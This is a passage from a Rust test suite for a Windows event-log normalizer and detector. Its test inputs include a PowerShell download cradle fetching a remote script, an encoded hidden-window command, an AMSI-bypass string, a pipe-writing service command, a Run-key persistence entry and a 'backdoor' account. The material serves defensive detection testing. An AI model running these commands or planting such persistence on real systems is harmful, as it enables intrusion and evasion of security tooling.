            for b in &RULES[i + 1..] {
                if a.channel == b.channel && a.provider == b.provider {
                    for id in a.ids {
                        assert!(!b.ids.contains(id), "duplicate rule {} {:?} {}", a.channel, a.provider, id);
                    }
                }
            }
        }
    }

    #[test]
    fn system_7045_service_install() {
        let ev = norm(fx!("system_7045"));
        assert_eq!(ev.category, EventCategory::Service);
        assert_eq!(ev.action, "service_install");
        let s = ev.service.as_ref().unwrap();
        assert_eq!(s.name, "Claude");
        assert_eq!(s.account.as_deref(), Some("LocalSystem"));
        assert!(s.exe.as_deref().unwrap().ends_with("cowork-svc.exe"));
        let src = ev.source.as_ref().unwrap();
        assert_eq!((src.kind.as_str(), src.code.as_deref(), src.record_id.as_deref()), ("eventlog", Some("7045"), Some("13999")));
        assert_eq!(src.name.as_deref(), Some("System"));
        assert!(ev.tags.contains(&"persistence".to_string()));
        assert!(ev.raw.is_none(), "raw is off by default privacy policy");
    }

    #[test]
    fn provider_mismatch_falls_back_to_log() {
        // A real System/7036 from a driver provider, not the SCM.
        let ev = norm(fx!("system_7036_nonscm"));
        assert_eq!(ev.category, EventCategory::Log);
        assert_eq!(ev.action, "log_record");
        assert_eq!(ev.fields["EventID"], 7036);
    }

    #[test]
    fn system_service_events() {
        let ev = norm(fx!("system_7040"));
        assert_eq!(ev.action, "service_config_change");
        assert_eq!(ev.service.as_ref().unwrap().name, "BITS");
        assert!(ev.fields.contains_key("old_start_type"));
        let ev = norm(fx!("system_7031"));
        assert_eq!(ev.action, "service_failed");
        assert_eq!(ev.service.as_ref().unwrap().name, "Cloudflared");
        assert_eq!(ev.outcome, Outcome::Failure);
        let ev = norm(fx!("system_7034"));
        assert_eq!(ev.service.as_ref().unwrap().name, "vgc");
    }

    #[test]
    fn boot_events() {
        assert_eq!(norm(fx!("system_6005")).action, "system_start");
        assert_eq!(norm(fx!("system_6006")).action, "system_shutdown");
        let ev = norm(fx!("system_6008"));
        assert_eq!((ev.action.as_str(), ev.severity), ("unexpected_shutdown", Severity::Medium));
        let ev = norm(fx!("system_1074"));
        assert_eq!(ev.action, "shutdown_initiated");
        assert_eq!(ev.process.as_ref().unwrap().name.as_deref(), Some("RuntimeBroker.exe"));
        assert_eq!(ev.actor.as_ref().unwrap().user.as_deref(), Some(r"WIN-TEST01\alice"));
    }

    #[test]
    fn unmapped_event_is_log_with_eventdata() {
        let ev = norm(fx!("system_10016"));
        assert_eq!(ev.category, EventCategory::Log);
        assert_eq!(ev.fields["param4"], "{2593F8B9-4EAF-457C-B68A-50F6B8EA6B54}");
        assert!(ev.message.contains("10016"));
    }

    #[test]
    fn application_crash_and_hang() {
        let ev = norm(fx!("application_1000"));
        assert_eq!((ev.category, ev.action.as_str()), (EventCategory::Application, "app_error"));
        let p = ev.process.as_ref().unwrap();
        assert_eq!(p.name.as_deref(), Some("crashpad_handler.exe"));
        assert_eq!(p.pid, Some(0x4b10));
        assert_eq!(ev.fields["exception_code"], "80000003");
        let ev = norm(fx!("application_1002"));
        assert_eq!(ev.process.as_ref().unwrap().name.as_deref(), Some("qemu-system-x86_64.exe"));
    }

    #[test]
    fn powershell_script_block() {
        let ev = norm(fx!("psop_4104"));
        assert_eq!((ev.category, ev.action.as_str()), (EventCategory::Process, "script_execution"));
        assert!(ev.fields["script_text"].as_str().unwrap().contains("$InboxIMEs"));
        assert!(!ev.fields.contains_key("ScriptBlockText"), "raw script field must not be copied");
        // Privacy: command lines off → script text omitted
        let pe = parse_event_xml(fx!("psop_4104")).unwrap();
        let mut o = NormalizeOptions::default();
        o.privacy.collect_cmdline = false;
        let ev = normalize(&pe, &o, None, None);
        assert!(!ev.fields.contains_key("script_text"));
        assert_eq!(ev.fields["script_text_omitted"], true);
        // Length cap
        o.privacy.collect_cmdline = true;
        o.max_script_len = 10;
        let ev = normalize(&pe, &o, None, None);
        assert_eq!(ev.fields["script_text"].as_str().unwrap().chars().count(), 11);
    }

    #[test]
    fn powershell_module_and_classic() {
        let ev = norm(fx!("psop_4103"));
        assert_eq!(ev.fields["command_name"], "Add-Type");
        assert!(ev.process.as_ref().unwrap().cmdline.as_deref().unwrap().contains("-ExecutionPolicy Bypass"));
        assert!(ev.tags.contains(&"execution_policy_bypass".to_string()));
        assert!(!ev.fields.contains_key("ContextInfo"));
        let ev = norm(fx!("winps_400"));
        assert_eq!(ev.action, "shell_execution");
        assert_eq!(ev.process.as_ref().unwrap().cmdline.as_deref(), Some("powershell Get-WinUserLanguageList"));
        assert!(!ev.fields.contains_key("data_2"), "classic details (command line) are not copied raw");
        assert_eq!(norm(fx!("winps_403")).action, "shell_stop");
        assert_eq!(norm(fx!("winps_600")).fields["provider_name"], "Variable");
    }

    #[test]
    fn script_indicator_detection() {
        let i = script_indicators("powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA");
        assert!(i.contains(&"encoded_command") && i.contains(&"hidden_window"), "{i:?}");
        let i = script_indicators("IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')");
        assert!(i.contains(&"download_cradle") && i.contains(&"invoke_expression"));
        assert!(script_indicators("Get-ChildItem C:\\").is_empty());
        assert!(script_indicators("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')").contains(&"amsi_bypass"));
        assert_eq!(indicator_severity(&["encoded_command", "download_cradle"], Severity::Info), Severity::High);
    }

    #[test]
    fn defender_events() {
        let ev = norm(fx!("defender_1116"));
        assert_eq!((ev.category, ev.action.as_str(), ev.severity), (EventCategory::Malware, "malware_detected", Severity::High));
        assert_eq!(ev.fields["threat_name"], "Trojan:Script/Wacatac.B!ml");
        assert_eq!(ev.file.as_ref().unwrap().path, r"C:\Users\alice\Downloads\sample.zip");
        assert_eq!(norm(fx!("defender_1117")).action, "malware_action");
        let ev = norm(fx!("defender_5007"));
        assert_eq!((ev.category, ev.action.as_str()), (EventCategory::Configuration, "config_change"));
        assert!(ev.fields["new_value"].as_str().unwrap().ends_with("0x0"));
        assert_eq!(norm(fx!("defender_5004")).action, "config_change");
        // Defender 1151 (health report) is not mapped
        assert_eq!(norm(fx!("defender_1151")).category, EventCategory::Log);
    }

    #[test]
    fn firewall_rule_events() {
        let ev = norm(fx!("firewall_2097"));
        assert_eq!((ev.category, ev.action.as_str()), (EventCategory::Network, "firewall_rule_change"));
        assert_eq!(ev.fields["change"], "added");
        assert_eq!(ev.fields["rule_direction"], "inbound");
        assert_eq!(ev.fields["rule_action"], "allow");
        assert_eq!(ev.severity, Severity::Medium);
        assert_eq!(norm(fx!("firewall_2099")).fields["change"], "modified");
        let ev = norm(fx!("firewall_2006"));
        assert_eq!(ev.fields["change"], "deleted");
        assert_eq!(ev.fields["rule_name"], "Defender Subsystem AI Platform Host");
    }

    #[test]
    fn lsm_sessions() {
        let ev = norm(fx!("lsm_21"));
        assert_eq!((ev.category, ev.action.as_str()), (EventCategory::Authentication, "session_open"));
        assert_eq!(ev.auth.as_ref().unwrap().user.as_deref(), Some(r"WIN-TEST01\alice"));
        assert_eq!(ev.auth.as_ref().unwrap().service.as_deref(), Some("console"));
        assert_eq!(norm(fx!("lsm_23")).action, "session_close");
        assert_eq!(norm(fx!("lsm_24")).fields["change"], "disconnected");
    }

    #[test]
    fn raw_only_with_privacy_opt_in() {
        let xml = fx!("system_7045");
        let pe = parse_event_xml(xml).unwrap();
        let mut o = NormalizeOptions::default();
        o.privacy.collect_raw = true;
        assert!(normalize(&pe, &o, None, Some(xml)).raw.unwrap().starts_with("<Event"));
    }

    // ----- Security channel: documented sample records (not readable unelevated) -----

    #[test]
    fn security_4624_logon() {
        let ev = norm(fx!("security_4624"));
        assert_eq!((ev.category, ev.action.as_str(), ev.outcome), (EventCategory::Authentication, "login_success", Outcome::Success));
        let a = ev.auth.as_ref().unwrap();
        assert_eq!(a.user.as_deref(), Some("alice"));
        assert_eq!(a.logon_type.as_deref(), Some("10"));
        assert_eq!(a.src_ip.as_deref(), Some("10.0.0.25"));
        assert_eq!(a.src_port, Some(51234));
        assert_eq!(a.method.as_deref(), Some("negotiate"));
        assert_eq!(ev.fields["logon_type_name"], "remote_interactive");
        assert!(ev.tags.contains(&"rdp".to_string()));
        assert_eq!(ev.fields["elevated_token"], true);
    }

    #[test]
    fn security_4625_failed_logon_reason() {
        let ev = norm(fx!("security_4625"));
        assert_eq!((ev.action.as_str(), ev.outcome), ("login_failed", Outcome::Failure));
        let a = ev.auth.as_ref().unwrap();
        assert_eq!(a.reason.as_deref(), Some("wrong password (0xC000006A)"));
        assert_eq!(a.src_ip.as_deref(), Some("203.0.113.7"));
        assert_eq!(a.method.as_deref(), Some("ntlm"));
    }

    #[test]
    fn security_4688_process_creation() {
        let ev = norm(fx!("security_4688"));
        let p = ev.process.as_ref().unwrap();
        assert_eq!(p.pid, Some(0x1a2c));
        assert_eq!(p.ppid, Some(0x5f0));
        assert_eq!(p.name.as_deref(), Some("powershell.exe"));
        assert_eq!(p.parent_name.as_deref(), Some("cmd.exe"));
        assert_eq!(p.cmdline.as_deref(), Some("powershell.exe -nop -w hidden -enc SQBFAFgA"));
        assert_eq!(p.integrity.as_deref(), Some("high"));
        assert_eq!(p.elevated, Some(true));
        assert!(!ev.fields.contains_key("CommandLine"));
        // privacy: no command lines
        let pe = parse_event_xml(fx!("security_4688")).unwrap();
        let mut o = NormalizeOptions::default();
        o.privacy.collect_cmdline = false;
        assert!(normalize(&pe, &o, None, None).process.unwrap().cmdline.is_none());
    }

    #[test]
    fn security_account_and_group_events() {
        let ev = norm(fx!("security_4720"));
        assert_eq!((ev.category, ev.action.as_str()), (EventCategory::Account, "user_create"));
        assert_eq!(ev.fields["target_user"], "backdoor");
        assert_eq!(ev.actor.as_ref().unwrap().user.as_deref(), Some("alice"));
        let ev = norm(fx!("security_4732"));
        assert_eq!(ev.action, "group_member_add");
        assert_eq!(ev.severity, Severity::High);
        assert_eq!(ev.fields["group_sid"], "S-1-5-32-544");
        assert!(ev.tags.contains(&"privileged_group".to_string()));
        let ev = norm(fx!("security_4740"));
        assert_eq!((ev.category, ev.action.as_str()), (EventCategory::Authentication, "account_locked"));
    }

    #[test]
    fn security_misc_events() {
        let ev = norm(fx!("security_1102"));
        assert_eq!((ev.category, ev.action.as_str(), ev.severity), (EventCategory::Configuration, "log_cleared", Severity::High));
        assert_eq!(ev.actor.as_ref().unwrap().user.as_deref(), Some("alice"));
        let ev = norm(fx!("security_4698"));
        assert_eq!(ev.action, "task_create");
        assert_eq!(ev.fields["task_command"], r"C:\Users\Public\updater.exe");
        assert!(ev.tags.contains(&"suspicious_task_action".to_string()));
        assert!(!ev.fields.contains_key("TaskContent"));
        let ev = norm(fx!("security_4697"));
        assert_eq!(ev.service.as_ref().unwrap().exe.as_deref(), Some(r"%COMSPEC% /c echo pwned > \\.\pipe\x"));
        assert_eq!(ev.severity, Severity::High);
        let ev = norm(fx!("security_4657"));
        assert_eq!(ev.registry.as_ref().unwrap().key, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run");
        assert_eq!(ev.registry.as_ref().unwrap().value_data.as_deref(), Some(r"C:\Temp\evil.exe"));
        let ev = norm(fx!("security_4769"));
        assert_eq!(ev.action, "service_ticket");
        assert!(ev.tags.contains(&"kerberos_rc4".to_string()));
        let ev = norm(fx!("security_4776"));
        assert_eq!((ev.action.as_str(), ev.outcome), ("login_failed", Outcome::Failure));
        let ev = norm(fx!("security_5157"));
        assert_eq!(ev.action, "firewall_block");
        assert_eq!(ev.network.as_ref().unwrap().protocol.as_deref(), Some("tcp"));
        assert_eq!(ev.network.as_ref().unwrap().direction.as_deref(), Some("outbound"));
    }

    #[test]
    fn helpers() {
        assert_eq!(num("0x1a"), Some(26));
        assert_eq!(num("26"), Some(26));
        assert_eq!(native_reg_path(r"\REGISTRY\MACHINE\SOFTWARE\X"), r"HKLM\SOFTWARE\X");
        assert_eq!(binary_utf16("7600670063000000").as_deref(), Some("vgc"));
        assert_eq!(dns_answers("type:  5 a.example.com;::ffff:93.184.216.34;"), vec!["a.example.com", "93.184.216.34"]);
        assert!(task_exec("<Task><Actions><Exec><Command>a.exe</Command></Exec></Actions></Task>").is_some());
        assert!(suspicious_command(r"C:\Users\bob\AppData\Roaming\x.exe"));
        assert!(!suspicious_command(r#""C:\Program Files\Vendor\svc.exe" -k"#));
    }
}
